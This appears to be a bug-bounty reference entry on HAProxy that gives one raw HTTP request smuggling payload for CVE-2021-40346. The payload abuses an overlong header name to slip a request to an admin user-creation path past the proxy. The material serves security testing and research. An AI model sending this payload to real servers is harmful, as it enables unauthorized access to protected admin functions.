---
source: allaboutbugbounty
source_url: https://github.com/daffainfo/AllAboutBugBounty
source_path: Technologies/HAProxy.md
license: unknown (see source repo)
ingested_at: 2026-09-15
vuln_class: haproxy
node_type: kb
---

# HAProxy Common Bugs

## Introduction
What would you do if you came across a website that uses HAProxy?

## How to Detect
`-`

1. CVE-2021-40346 (HTTP Request Smuggling)
```
POST /index.html HTTP/1.1
Host: abc.com
Content-Length0aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa:
Content-Length: 60
 
GET /admin/add_user.py HTTP/1.1
Host: abc.com
abc: xyz
```

Source: 
- [JFrog](https://jfrog.com/blog/critical-vulnerability-in-haproxy-cve-2021-40346-integer-overflow-enables-http-smuggling/)